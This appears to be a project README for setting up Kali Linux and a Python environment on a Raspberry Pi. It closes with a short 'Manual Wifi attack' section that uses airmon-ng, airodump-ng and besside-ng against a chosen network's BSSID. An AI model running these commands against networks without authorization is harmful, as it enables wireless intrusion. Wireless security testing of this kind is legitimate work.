# Install Kali to a raspi
* Download the [Raspberry Pi imager](https://www.raspberrypi.com/software/)
* Go to the Kali site and download the a [Kali ARM image](https://www.kali.org/get-kali/#kali-arm) for the appropriate Raspi hardware that you have. 
# Set up a virtual python environment on the raspi
* Install dependencies
```
apt install python3-pip build-essential libffi-dev python3-dev python3-setuptools libssl-dev
apt install python3.8-venv
```
* Install virtualenv with pip
```
pip3 install virtualenvwrapper
```
* Create a virtual environment in the directory
```
python3 -m venv venv 
```
* Use the virtual environment
```
source venv/bin/activate
```
* Install wheel
```
pip3 install wheel
```
* Install the requirements.txt 
```
pip3 install -r requirements.txt
```
# Manual Wifi attack
```
sudo airmon-ng start (interface)
sudo airodump-ng (interface)
```
* Pull the BSSID of the network you want to target
```
sudo besside-ng -b (bssid) (interface name) 
```